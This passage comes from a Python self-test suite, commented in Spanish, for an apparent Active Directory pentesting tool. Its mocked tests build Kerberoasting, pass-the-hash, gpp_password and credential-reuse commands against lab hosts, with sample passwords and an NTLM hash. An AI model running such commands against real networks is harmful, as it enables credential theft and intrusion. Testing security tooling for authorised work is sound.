        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"
    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_missing_impacket, _fake_getnp_suggest)
    try:
        _gres_missing = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                             [("wwhite", "Secret123")], domain="inlanefreight.local")
    finally:
        globals()["have"] = _real_have_g1b
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest)
    _gfind_missing = next(r for r in _gres_missing if r["proto"] == "reuse-ldap")
    assert "FAKE_GETNPUSERS (impacket-scripts / pip install impacket)" in _gfind_missing["missing"]
    assert "FAKE_GETUSERSPNS (impacket-scripts / pip install impacket)" in _gfind_missing["missing"]
    _gstep_missing = next(s for s in _gfind_missing["steps"] if "FAKE_GETNPUSERS" in s["cmd"])
    assert "no está instalado" in _gstep_missing["note"] and "CORTADO por timeout" not in _gstep_missing["note"]
    _kstep_missing = next(s for s in _gfind_missing["steps"] if "FAKE_GETUSERSPNS" in s["cmd"])
    assert "no está instalado" in _kstep_missing["note"] and "CORTADO por timeout" not in _kstep_missing["note"]

    _getnp_cmds2, _getspn_cmds2 = [], []

    def _fake_ldap_getnp_track(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_GETNPUSERS":
            _getnp_cmds2.append(cmd)
            return 0, ""
        if cmd[0] == "FAKE_GETUSERSPNS":
            _getspn_cmds2.append(cmd)
            return 0, ""
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"

    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_ldap_getnp_track, _fake_getnp_suggest)
    try:
        _gres2 = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                      [("wwhite", "Secret123")])   # domain=None
    finally:
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest)
    assert _getnp_cmds2 == [] and _getspn_cmds2 == []   # sin dominio: ni se intenta ejecutar
    _gfind2 = next(r for r in _gres2 if r["proto"] == "reuse-ldap")
    assert any("FAKE_GETNPUSERS" in n and "DOMINIO" in n and "-request" in n for n in _gfind2["next"])
    assert any("FAKE_GETUSERSPNS" in n and "DOMINIO" in n and "-request" in n for n in _gfind2["next"])

    # Regresión #M8: GetUserSPNs/GetNPUsers (Fase 5d) detectaban el clock skew (KRB_AP_ERR_SKEW)
    # pero no resincronizaban ni reintentaban — a diferencia de certipy y _kerberos_fallback, que
    # sí lo hacen. Con ntpdate instalado y funcionando, debe re-sincronizar y repetir UNA vez: si
    # el 2º intento SÍ saca hashes, el hallazgo final debe ser el de ÉXITO, no "NO CONCLUYENTE".
    _m8_skew_out = ("Impacket v0.13.1\n[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)")

    def _fake_m8_skew_then_ok(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "FAKE_GETUSERSPNS_M8":
            if not _fake_m8_skew_then_ok.calls["spn"]:
                _fake_m8_skew_then_ok.calls["spn"] += 1
                return 1, _m8_skew_out
            Path(cmd[cmd.index("-outputfile") + 1]).write_text("$krb5tgs$23$*svc_sql$DOM$cifs~hash\n")
            return 0, "Impacket v0.13.1"
        if cmd[0] == "ntpdate" or (cmd[0] == "sudo" and "ntpdate" in cmd):
            return 0, "CLOCK: time stepped by 50.0 seconds"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "LDAP 10.0.0.1 389 DC01 [+] (enum ok)"
        return 0, "LDAP 10.0.0.1 389 DC01 [+] inlanefreight\\wwhite:Secret123"
    _fake_m8_skew_then_ok.calls = {"spn": 0}
    _real_have_m8 = globals()["have"]
    globals()["have"] = lambda name: name == "ntpdate"
    globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
        (lambda: "FAKE_NXC"), _fake_m8_skew_then_ok,
        lambda script: "FAKE_GETUSERSPNS_M8" if script == "GetUserSPNs" else "FAKE_GETNPUSERS_M8")
    try:
        # base temporal: el fichero de '-outputfile' NUNCA debe caer en el directorio de quien lanza --selftest
        _m8_res = provided_creds_check("10.0.0.1", [{"port": 389, "name": "ldap"}, {"port": 88, "name": "kerberos-sec"}],
                                       [("wwhite", "Secret123")], domain="inlanefreight.local",
                                       base=Path(_tf_g1.mkdtemp()))
    finally:
        globals()["have"] = _real_have_m8
        globals()["nxc_bin"], globals()["run_capture"], globals()["_impacket_suggest_bin"] = (
            _real_nxc_bin2, _real_run_capture, _real_impacket_suggest)
    _m8_fp = next(r for r in _m8_res if r["proto"] == "reuse-ldap")
    assert any(s == "alta" and "1 hash(es) de Kerberoast" in t for s, t in _m8_fp["findings"]), _m8_fp["findings"]
    assert not any("NO CONCLUYENTE" in t for _s, t in _m8_fp["findings"]), _m8_fp["findings"]
    assert any("ntpdate" in s["cmd"] for s in _m8_fp["steps"]), _m8_fp["steps"]

    # Regresión: MySQL/PostgreSQL en provided_creds_check() (Fase 5d) — antes esos dos protocolos
    # nunca entraban en `buckets` (_NXC_PROTO_OF no los tiene: no son protocolos de nxc), así que
    # las ramas que llamaban a _db_enum para ellos eran código muerto, inalcanzable de verdad.
    # Ahora pasan por _db_cred_test (cliente CLI real, mysql/psql) en vez de por nxc.
    _real_have_db = globals()["have"]
    globals()["have"] = lambda name: name in ("mysql", "psql")

    def _fake_db_rc(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "mysql":
            return (0, "1") if kw.get("env", {}).get("MYSQL_PWD") == "goodpw" else (1, "ERROR 1045: Access denied")
        if cmd[0] == "psql":
            return (0, "1") if kw.get("env", {}).get("PGPASSWORD") == "goodpw" else (1, "FATAL: password authentication failed")
        return 0, ""
    globals()["run_capture"] = _fake_db_rc
    try:
        _dbres = provided_creds_check("10.0.0.1",
            [{"port": 3306, "name": "mysql"}, {"port": 5432, "name": "postgresql"}],
            [("root", "goodpw")])
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_db, _real_run_capture
    assert {r["proto"] for r in _dbres} == {"reuse-mysql", "reuse-postgres"}   # antes ni se intentaba
    _dbfindings = {(s, t) for r in _dbres for s, t in r["findings"]}
    assert any(s == "alta" and "MYSQL" in t and "válida" in t for s, t in _dbfindings)
    assert any(s == "alta" and "POSTGRES" in t and "válida" in t for s, t in _dbfindings)
    # la contraseña NUNCA en el argv (va por variable de entorno MYSQL_PWD/PGPASSWORD); en el
    # comando GUARDADO sale en claro por defecto (nota '(MYSQL_PWD=...)'), igual que el resto
    # de la Fase 5d — enmascarable con --hide-secrets.
    assert any("goodpw" in _st["cmd"] for _r in _dbres for _st in _r["steps"])
    # pass-the-hash (-H) no aplica a auth de BD: ni lo intenta, deja dicho por qué
    globals()["have"] = lambda name: name in ("mysql", "psql")
    globals()["run_capture"] = _fake_db_rc
    try:
        _dbres_h = provided_creds_check("10.0.0.1", [{"port": 3306, "name": "mysql"}],
                                        [("root", "AAAA")], is_hash=True)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_db, _real_run_capture
    assert any("pass-the-hash" in t for s, t in _dbres_h[0]["findings"])
    assert not _dbres_h[0]["steps"]   # no se ejecutó ningún intento real

    # Regresión: SIN nxc instalado pero con SMB *y* MySQL detectados — antes la función entera
    # abortaba en la primera línea con "nxc no está instalado" (ni probaba mysql, que no lo
    # necesita). Ahora SMB se salta avisando y mysql se prueba igual.
    globals()["nxc_bin"] = lambda: None
    globals()["have"] = lambda name: name == "mysql"
    globals()["run_capture"] = _fake_db_rc
    try:
        _dbmix = provided_creds_check("10.0.0.1",
            [{"port": 445, "name": "microsoft-ds"}, {"port": 3306, "name": "mysql"}],
            [("root", "goodpw")])
    finally:
        globals()["nxc_bin"], globals()["have"], globals()["run_capture"] = _real_nxc_bin2, _real_have_db, _real_run_capture
    assert {r["proto"] for r in _dbmix} == {"reuse-mysql"}   # smb se saltó (sin nxc), mysql no lo necesitaba
    assert any(s == "alta" and "MYSQL" in t for r in _dbmix for s, t in r["findings"])

    # _creds_enum en pass-the-hash (-H): la enum usa -H <hash> (no -p). En el ARGV (mientras
    # nxc corre de verdad) el hash va literal — nxc no admite ahí el truco de fichero que SÍ
    # tiene -p, así que es inevitable, igual que si lo escribieras tú a mano. En lo que queda
    # GUARDADO (el comando MOSTRADO en steps/informe) se trata igual que una contraseña
    # (en claro por defecto, enmascarable con --hide-secrets): un hash NTLM es tan
    # reutilizable como la contraseña en claro.
    _enr_cmds2 = []

    def _fake_enrich_rc2(cmd, timeout=None, quiet=False, **kw):
        _enr_cmds2.append(cmd)
        if "--shares" in cmd:
            return 0, "SMB 10.0.0.1 445 DC01 [+] x\\admin:\nSMB 10.0.0.1 445 DC01 C$          READ,WRITE"
        if any(m in cmd for m in _ENUM_MODS):
            return 0, "ok"
        return 0, "SMB 10.0.0.1 445 DC01 [+] x\\admin: (Pwn3d!)"   # login PtH con Pwn3d

    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), _fake_enrich_rc2
    try:
        _hres = provided_creds_check("10.0.0.1", [{"port": 445, "name": "microsoft-ds"}],
                             [("admin", "31d6cfe0d16ae931b73c59d7e0c089c0")], is_hash=True)
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxc_bin2, _real_run_capture
    _sh = next(c for c in _enr_cmds2 if "--shares" in c)
    assert "-H" in _sh and "-p" not in _sh                                # pass-the-hash: -H, no -p
    assert "31d6cfe0d16ae931b73c59d7e0c089c0" in _sh                      # el argv SÍ lo lleva (nxc lo exige literal — inevitable)
    _hcmds_shown = " ".join(s["cmd"] for s in _hres[0]["steps"])
    assert "31d6cfe0d16ae931b73c59d7e0c089c0" in _hcmds_shown             # y el comando GUARDADO (lo que ve el informe) también lo muestra por defecto
    # El HALLAZGO sí muestra el hash aportado: es input del operador y sirve para ver CUÁL cred
    # funcionó (pedido en vivo, "se esconde el hash" — antes salía «admin:***», inservible).
    _hfind = " ".join(t for _s, t in _hres[0]["findings"])
    assert "admin:31d6cfe0d16ae931b73c59d7e0c089c0" in _hfind, _hfind

    # _cmd_label: etiqueta de los latidos de progreso — lo CRÍTICO es que NUNCA filtre la
    # credencial (un 'GetUserSPNs dominio/user:pass' la lleva en el argv posicional).
    assert _cmd_label(["nxc", "ldap", "10.0.0.1", "-u", "BR086", "-p", "/tmp/x.pw", "--groups", "Domain Admins"]) \
        == "nxc ldap --groups Domain Admins"
    assert _cmd_label(["nxc", "smb", "10.0.0.1", "-u", "BR086", "-p", "/tmp/x.pw", "-M", "gpp_password"]) \
        == "nxc smb -M gpp_password"
    # impacket: la contraseña va en el argv posicional (dominio/user:pass) → NO debe aparecer
    _lbl_imp = _cmd_label(["GetUserSPNs", "inlanefreight.local/BR086:Welcome1", "-request", "-dc-ip", "10.0.0.1",
                           "-outputfile", "/tmp/k.txt"])
    assert "Welcome1" not in _lbl_imp and "BR086" not in _lbl_imp, _lbl_imp
    assert _lbl_imp == "GetUserSPNs -request"   # solo binario + flag de acción, sin el posicional con la cred
    # pass-the-hash: el hash tampoco (va tras -H, y -hashes es auth)
    _lbl_h = _cmd_label(["nxc", "smb", "10.0.0.1", "-u", "u", "-H", "31d6cfe0d16ae931b73c59d7e0c089c0", "--shares"])
    assert "31d6cfe0d16ae931b73c59d7e0c089c0" not in _lbl_h and _lbl_h == "nxc smb --shares"

    # _run_capture_retry: late de vida cuando la llamada BLOQUEANTE tarda más que el intervalo
    # (consulta lenta por un túnel) — sin esto la pantalla se queda muda y parece un cuelgue.
    import builtins as _bi
    import time as _t_hb
    _orig_print = _bi.print
    _beats = []

    def _fake_slow_rc(cmd, timeout=None, quiet=False, **kw):
        _t_hb.sleep(0.25)   # más que el heartbeat_interval de abajo → debe latir ≥1 vez
        return 0, "ok"
    globals()["run_capture"] = _fake_slow_rc
    _bi.print = lambda *a, **k: (_beats.append(a[0] if a else ""), None)[1]
    try:
        _rc_hb, _out_hb = _run_capture_retry(["nxc", "ldap", "10.0.0.1", "-u", "u", "-p", "/tmp/x.pw", "--groups", "Domain Admins"],
                                             timeout=10, heartbeat_interval=0.1)
    finally:
        _bi.print = _orig_print
        globals()["run_capture"] = _real_run_capture
    assert _out_hb == "ok"
    assert any("Domain Admins" in str(b) and "en curso" in str(b) for b in _beats), _beats   # latió, con la etiqueta correcta

    # rápida (termina antes del intervalo) → NO late, sin ruido
    _beats2 = []
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (0, "rápido")
    _bi.print = lambda *a, **k: (_beats2.append(a[0] if a else ""), None)[1]
    try:
        _run_capture_retry(["nxc", "smb", "10.0.0.1", "-u", "u", "-p", "/tmp/x.pw", "--shares"],
                           timeout=10, heartbeat_interval=5)
    finally:
        _bi.print = _orig_print
        globals()["run_capture"] = _real_run_capture
    assert not any("en curso" in str(b) for b in _beats2)   # terminó antes del intervalo: ni un latido

    # _run_capture_retry: reintenta SOLO si la salida viene completamente vacía (síntoma de
    # fallo transitorio de conexión, no de "no hay nada que reportar") — el caso real que
    # motivó esto: --shares/--pass-pol/--rid-brute con una credencial YA válida salieron
    # vacíos en un run real, pero el MISMO comando a mano, repetido, funcionó.
    _retry_calls = []

    def _fake_empty_then_ok(cmd, timeout=None, quiet=False, **kw):
        _retry_calls.append(cmd)
        return (0, "con contenido") if len(_retry_calls) > 1 else (1, "")
    globals()["run_capture"] = _fake_empty_then_ok
    try:
        _rc, _out = _run_capture_retry(["nxc", "smb", "x"], timeout=10)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_retry_calls) == 2 and _out == "con contenido"   # 1er intento vacío → reintenta → 2º sí tiene salida

    _retry_calls2 = []
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (_retry_calls2.append(cmd), (1, ""))[1]
    try:
        _rc2, _out2 = _run_capture_retry(["nxc", "smb", "x"], timeout=10)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_retry_calls2) == 2   # 1 intento + 1 reintento (retries=1 por defecto), no más
    assert "sin salida" in _out2 and "repite" in _out2   # sigue vacío tras reintentar: lo dice explícitamente, no "sin hallazgos"

    _retry_calls3 = []
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (_retry_calls3.append(cmd), (0, "ok a la primera"))[1]
    try:
        _run_capture_retry(["nxc", "smb", "x"], timeout=10)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_retry_calls3) == 1   # con salida real desde el 1er intento, NO reintenta

    # Un vacío que AGOTÓ el timeout NO se reintenta (no es un vacío transitorio: el objetivo
    # respondió lento/colgado, y repetir malgastaría otro timeout entero). Caso real: 'nxc ldap'
    # anónimo por un túnel corría 40s, salía vacío y se relanzaba otros 40s (×3 usuarios). El fake
    # CONSUME su timeout (sleep) y vuelve vacío → debe quedarse en 1 sola llamada.
    import time as _time_rto
    _retry_calls4 = []

    def _fake_empty_timeout(cmd, timeout=None, quiet=False, **kw):
        _retry_calls4.append(cmd)
        _time_rto.sleep(timeout or 0)   # simula agotar el timeout
        return (None, "")               # run_capture devuelve rc=None + parcial vacío al expirar
    globals()["run_capture"] = _fake_empty_timeout
    try:
        _run_capture_retry(["nxc", "ldap", "x"], timeout=0.15)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_retry_calls4) == 1, f"un timeout no debe reintentarse ({len(_retry_calls4)} llamadas)"
    # control: el MISMO vacío pero INMEDIATO (sin consumir el timeout) SÍ se reintenta
    _retry_calls5 = []
    globals()["run_capture"] = lambda cmd, timeout=None, quiet=False, **kw: (_retry_calls5.append(cmd), (0, ""))[1]
    try:
        _run_capture_retry(["nxc", "ldap", "x"], timeout=10)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_retry_calls5) == 2, f"un vacío inmediato sí se reintenta ({len(_retry_calls5)} llamadas)"

    # _run_capture_progressive: procesos REALES (python3 -c, sin red) para probar el timing de
    # verdad, no un mock — es lo que hace falta pedir "¿esto sigue corriendo con sentido o se
    # quedó colgado?", que un run_capture() simple no puede contestar. Caso real que lo motivó:
    # --users contra un AD con muchos usuarios cortado por un timeout FIJO antes de terminar
    # (reportado en vivo: "no he pillado un user, creo que se cortó").
    import time as _time_rcp
    _t0 = _time_rcp.monotonic()
    # Crece (5 líneas con pausas) y luego se "cuelga" — debe cortar poco después de que el
    # crecimiento se PARE (stall_timeout), sin esperar ni el techo de seguridad ni el colgado.
    _rc_p, _out_p = _run_capture_progressive(
        ["python3", "-c", "import sys,time\n"
         "for i in range(5):\n print(f'user{i}'); sys.stdout.flush(); time.sleep(0.1)\n"
         "time.sleep(100)"],
        timeout=30, stall_timeout=1, poll_interval=0.1, quiet=True)
    _elapsed_p = _time_rcp.monotonic() - _t0
    assert _out_p.splitlines() == ["user0", "user1", "user2", "user3", "user4"], _out_p
    assert _elapsed_p < 10, _elapsed_p          # cortado por el estancamiento, NO esperó el colgado de 100s
    assert _rc_p is not None and _rc_p < 0      # terminado con señal (SIGTERM), no "acabó solo"

    # Latido de vida cada heartbeat_interval, SIEMPRE (incluso con quiet=True) — bug real
    # reportado en vivo: contra un AD de >2000 usuarios, 15 minutos sin NINGUNA señal en pantalla
    # durante --users/--rid-brute, sin forma de distinguir "sigue avanzando" de "se colgó" (y
    # ad_users.txt tampoco ayuda: se escribe UNA VEZ al terminar, no según va progresando).
    import contextlib as _cl_rcp
    import io as _io_rcp
    _buf_rcp = _io_rcp.StringIO()
    with _cl_rcp.redirect_stdout(_buf_rcp):
        _run_capture_progressive(
            ["python3", "-c", "import sys,time\n"
             "for i in range(6):\n print(f'x{i}'); sys.stdout.flush(); time.sleep(0.1)"],
            timeout=30, stall_timeout=300, poll_interval=0.1, quiet=True, heartbeat_interval=0.2)
    _hb_out = _buf_rcp.getvalue()
    assert "sigue esperando" in _hb_out and "línea(s) de salida hasta ahora" in _hb_out, _hb_out
    # Una espera CORTA (bajo el intervalo de latido) no imprime ninguno — no es ruido para el
    # caso normal (la mayoría de --users/--pass-pol terminan en segundos).
    _buf_rcp2 = _io_rcp.StringIO()
    with _cl_rcp.redirect_stdout(_buf_rcp2):
        _run_capture_progressive(["python3", "-c", "print('rapido')"],
                                 timeout=30, stall_timeout=300, poll_interval=0.2, quiet=True)
    assert "sigue esperando" not in _buf_rcp2.getvalue()

    # Termina SOLO antes de cualquier límite → vuelve casi al instante, sin esperar nada de más.
    _t1 = _time_rcp.monotonic()
    _rc_p2, _out_p2 = _run_capture_progressive(
        ["python3", "-c", "print('a'); print('b'); print('c')"],
        timeout=30, stall_timeout=300, poll_interval=0.3, quiet=True)
    assert _time_rcp.monotonic() - _t1 < 5
    assert _rc_p2 == 0 and _out_p2.splitlines() == ["a", "b", "c"]

    # Sigue creciendo SIN PARAR hasta el techo de seguridad absoluto `timeout` → se corta ahí
    # igualmente (protección contra un proceso de verdad en bucle, no solo contra uno colgado).
    _t2 = _time_rcp.monotonic()
    _rc_p3, _out_p3 = _run_capture_progressive(
        ["python3", "-c", "import sys,time\n"
         "while True:\n print('x'); sys.stdout.flush(); time.sleep(0.05)"],
        timeout=0.6, stall_timeout=300, poll_interval=0.1, quiet=True)
    _elapsed_p3 = _time_rcp.monotonic() - _t2
    assert 0.4 < _elapsed_p3 < 5, _elapsed_p3   # cortado por el techo (~0.6s), no por el stall (300s)
    assert len(_out_p3.splitlines()) >= 2        # SÍ capturó progreso real antes de cortar

    # Binario inexistente → (None, ""), igual que run_capture.
    assert _run_capture_progressive(["/no/existe/binario_xyz"], timeout=5, stall_timeout=2, quiet=True) == (None, "")

    # _nxc_try_cred (reuse chain): una credencial VÁLIDA que sale vacía a la primera (fallo
    # transitorio SMB) NO debe darse por inválida — bug real confirmado en vivo con AB920:weasal,
    # que salió vacío en la reutilización y luego a mano autenticó (Pwn3d!). Ahora usa
    # _run_capture_retry: vacío → reintenta → el 2º intento trae el [+]/(Pwn3d!) y ok/pwn=True.
    _tc_calls = []
    def _fake_tc_empty_then_pwn(cmd, timeout=None, quiet=False, **kw):
        _tc_calls.append(cmd)
        return (0, "SMB 172.16.7.50 445 MS01 [+] INLANEFREIGHT.LOCAL\\AB920:weasal (Pwn3d!)") if len(_tc_calls) > 1 else (1, "")
    globals()["run_capture"] = _fake_tc_empty_then_pwn
    try:
        _tc_ok, _tc_pwn, _tc_safe, _tc_shown = _nxc_try_cred("FAKE_NXC", "smb", "172.16.7.50", "AB920", "weasal", False, False, 445, 445)
    finally:
        globals()["run_capture"] = _real_run_capture
    assert len(_tc_calls) == 2 and _tc_ok and _tc_pwn, (len(_tc_calls), _tc_ok, _tc_pwn)   # vacío→reintento→Pwn3d!

    # confirm_creds_spray: combo pequeño (<= umbral) no toca nada; combo grande SIN terminal
    # real tampoco debe bloquear ni mutar (ni llamar a input() — isatty forzado a False a
    # propósito, no hay forma segura de probar la rama interactiva sin arriesgar un selftest
    # colgado esperando stdin de verdad).
    _real_isatty = sys.stdin.isatty
    sys.stdin.isatty = lambda: False
    try:
        _ul2 = _tmpfile("\n".join(f"u{i}" for i in range(10)))
        _pl2 = _tmpfile("\n".join(f"p{i}" for i in range(10)))
        _small = _pc(user_list=_ul2, password="x")                        # 10×1 = 10, bajo el umbral
        confirm_creds_spray(_small)
        assert _small.user_list == _ul2                                   # no lo tocó
        _big = _pc(user_list=_ul2, pass_list=_pl2)                        # 10×10 = 100, sobre el umbral
        import contextlib as _cl_csp
        import io as _io_csp
        _csp_out = _io_csp.StringIO()
        with _cl_csp.redirect_stdout(_csp_out):
            confirm_creds_spray(_big)                                     # no debe bloquear ni petar
        assert _big.user_list == _ul2 and _big.pass_list == _pl2          # sin terminal: avisa y sigue, no limpia
        # sugerencia de brutespray (modo spray con pacing) junto al aviso de spray grande
        assert "brutespray" in _csp_out.getvalue() and "-spray-delay" in _csp_out.getvalue()
        # con varios objetivos no se comprueba la política de bloqueo de ninguno (no se
        # sabría de cuál avisar) — rama que nunca llama a nxc_bin()/toca la red.
        _multi = _pc(user_list=_ul2, pass_list=_pl2)
        confirm_creds_spray(_multi, targets=[("10.0.0.1", ""), ("10.0.0.2", "")])
        assert _multi.user_list == _ul2 and _multi.pass_list == _pl2
        os.unlink(_ul2); os.unlink(_pl2)
    finally:
        sys.stdin.isatty = _real_isatty
    assert sanitize("a\nb\tc\x07d") == "a\nb\tc d"
    assert looks_domain_joined([{"port": 445, "scripts": {}}], {"x": "Domain name: corp.local"})
    assert not looks_domain_joined([{"port": 445, "scripts": {}}], {"x": "Workgroup: WINMEDIUM"})
    _rd = "Retrieving endpoint list from 1.1.1.1\nProtocol: [MS-RSP]\nncalrpc:[LRPC-abc]\nncalrpc:[LRPC-def]"
    assert "MS-RSP" in _condense_rpcdump(_rd) and "+2 bindings ncalrpc" in _condense_rpcdump(_rd)
    # UDP open|filtered no se footprintea (falsos positivos); TCP open y UDP open sí
    assert _confirmed_open({"proto": "tcp", "state": "open"})
    assert _confirmed_open({"proto": "udp", "state": "open"})
    assert not _confirmed_open({"proto": "udp", "state": "open|filtered"})
    # WHOIS / crt.sh / wafw00f: parsers puros (sin red)
    _whois_out = ("Registrar: Amazon Registrar, Inc.\nCreation Date: 2019-08-05T22:43:09Z\n"
                  "Registry Expiry Date: 2024-08-05T22:43:09Z\nName Server: NS-1.AWSDNS-34.ORG\n"
                  "Name Server: NS-2.AWSDNS-05.CO.UK\n")
    _wi = _parse_whois(_whois_out)
    assert _wi["registrar"] == "Amazon Registrar, Inc." and _wi["created"] == "2019-08-05T22:43:09Z"
    assert _wi["expires"] == "2024-08-05T22:43:09Z" and len(_wi["ns"]) == 2
    assert _parse_whois("no matches found")["registrar"] is None
    assert _parse_wayback('[["original"],["http://example.com/old.php"],'
                           '["http://example.com/old.php"],["http://example.com/backup.zip"]]') == \
        ["http://example.com/backup.zip", "http://example.com/old.php"]   # dedup + sort, salta la cabecera
    assert _parse_wayback("") == []          # sin capturas: el CDX API devuelve "" (ni "[]")
    assert _parse_wayback("not json") == []  # respuesta no-JSON: no revienta
    # Regresión: JSON VÁLIDO pero que no es una lista (200 con "null" o un objeto — visto en
    # mantenimiento/rate-limit del CDX API) no debe reventar con TypeError al hacer rows[1:];
    # antes esa línea quedaba FUERA del try/except que solo protegía el json.loads.
    assert _parse_wayback("null") == []
    assert _parse_wayback('{"error": "rate limited"}') == []
    # hackertarget.com/hostsearch: CSV 'host,ip' por línea → hostnames únicos, en minúscula,
    # ordenados; dedup de líneas repetidas; los mensajes de error del free tier (cuota
    # agotada, dominio sin resultados) se tratan como "sin resultados", no como un parseo roto.
    assert _parse_hackertarget_hostsearch(
        "www.example.com,93.184.216.34\nAPI.example.com,93.184.216.35\n"
        "www.example.com,93.184.216.34\n") == ["api.example.com", "www.example.com"]
    assert _parse_hackertarget_hostsearch("") == []
    assert _parse_hackertarget_hostsearch("error check your search parameter") == []
    assert _parse_hackertarget_hostsearch("API count exceeded - Increase Quota with Membership") == []
    assert _parse_hackertarget_hostsearch("sin comas ni csv") == []
    # DNS: parser de registros de dig (salta comentarios ';'/vacías) + extracción de TXT (flags/secretos)
    _axfr = ("; <<>> DiG <<>>\n"
             'hr.inlanefreight.htb. 604800 IN SOA inlanefreight.htb. root.inlanefreight.htb. 2 604800 86400 2419200 604800\n'
             'hr.inlanefreight.htb. 604800 IN TXT "HTB{flag_en_dns}"\n'
             'hr.inlanefreight.htb. 604800 IN NS ns.inlanefreight.htb.\n'
             "\n;; Query time: 1 msec")
    _axfr_recs = _dns_zone_records(_axfr)
    assert len(_axfr_recs) == 3 and all(not r.startswith(";") for r in _axfr_recs)   # 3 registros, 0 comentarios/vacías
    assert _dns_txt_values(_axfr_recs) == ["HTB{flag_en_dns}"]                        # el TXT (posible flag) se extrae
    assert _dns_txt_values(["x. IN NS ns.x.", "x. IN A 1.2.3.4"]) == []               # sin TXT → []
    assert _dns_zone_records("") == [] and _dns_zone_records(";; solo comentarios") == []
    # _dns_zone_hostnames: FQDN del volcado AXFR → vhosts/hosts nuevos (el botín real del AXFR)
    _zrecs = [
        "trick.htb.                604800  IN  SOA  trick.htb. root.trick.htb. 2 604800 86400 2419200 604800",
        "trick.htb.                604800  IN  NS   trick.htb.",
        "trick.htb.                604800  IN  A    127.0.0.1",
        "preprod-payroll.trick.htb. 604800 IN  CNAME trick.htb.",
        "domaindnszones.trick.htb. 604800  IN  A    10.0.0.1",
    ]
    assert _dns_zone_hostnames(_zrecs, "trick.htb") == ["preprod-payroll.trick.htb"], _dns_zone_hostnames(_zrecs, "trick.htb")
    assert "root.trick.htb" not in _dns_zone_hostnames(_zrecs, "trick.htb")   # el RNAME de la SOA NO es un host
    assert _dns_zone_hostnames([], "trick.htb") == [] and _dns_zone_hostnames(_zrecs, "") == []
    # fp_dns_nameservers: `dig NS <dom> +short` → hostnames de los NS reales (sin el punto
    # final, en minúscula, dedupe) — esto es lo que permite atacar los NS de verdad
    # (ns1-3.<dominio>) en vez de limitarse al IP escaneado, que casi nunca ES el DNS.
    assert _parse_ns_records("ns1.inlanefreight.com.\nNS2.inlanefreight.com.\nns1.inlanefreight.com.\n") == \
        ["ns1.inlanefreight.com", "ns2.inlanefreight.com"]
    assert _parse_ns_records("") == [] and _parse_ns_records(";; connection timed out") == []
    # -D/--domain alias de --vhost: iguales/uno solo → ok; distintos → error (mismo campo)
    assert _reconcile_domain(None, "a.htb") == "a.htb"      # solo --domain
    assert _reconcile_domain("a.htb", None) == "a.htb"      # solo --vhost
    assert _reconcile_domain("a.htb", "a.htb") == "a.htb"   # ambos, iguales → ok
    assert _reconcile_domain(None, None) is None            # ninguno
    try:
        _reconcile_domain("a.htb", "b.htb"); raise AssertionError("debería petar con dominios distintos")
    except ValueError:
        pass
    # SMTP user enum: parsea 'IP: user@dom exists' → parte local, dedup
    assert _parse_smtp_user_enum("10.129.18.136: marlin@inlanefreight.htb exists\n10.129.18.136: nope@x <no such user>") == ["marlin"]
    assert _parse_smtp_user_enum("1.2.3.4: john exists\n1.2.3.4: john exists") == ["john"]   # sin dominio + dedup
    assert _parse_smtp_user_enum("######## Scan started ########\n0 results.") == []
    # SMTP open relay: solo el positivo real (el negativo 'isn't an open relay' también lleva 'relay')
    assert _smtp_is_open_relay("Server is an open relay (14/16 tests)") is True
    assert _smtp_is_open_relay("Server isn't an open relay, authentication needed") is False
    assert _smtp_is_open_relay("") is False
    # #20: AUTH sin STARTTLS en puerto en claro → sniffable; con STARTTLS o en 465 (TLS implícito) no.
    assert _smtp_auth_no_starttls(["AUTH", "SIZE"], 25) is True
    assert _smtp_auth_no_starttls(["AUTH", "STARTTLS"], 25) is False
    assert _smtp_auth_no_starttls(["AUTH"], 465) is False
    assert _smtp_auth_no_starttls(["SIZE"], 25) is False
    # #22: fp_redis saca la versión del INFO para cruzar CVEs.
    _real_have_r22, _real_rc_r22 = globals()["have"], run_capture
    globals()["have"], globals()["run_capture"] = (lambda *_a, **_k: True), (lambda *a, **k: (0, "# Server\r\nredis_version:6.0.16\r\n"))
    try:
        _fr22 = fp_redis("1.2.3.4", [{"port": 6379, "name": "redis", "scripts": {}}], [], {}, False)
    finally:
        globals()["have"], globals()["run_capture"] = _real_have_r22, _real_rc_r22
    assert any(s == "info" and "versión 6.0.16" in t for s, t in _fr22["findings"]), _fr22["findings"]
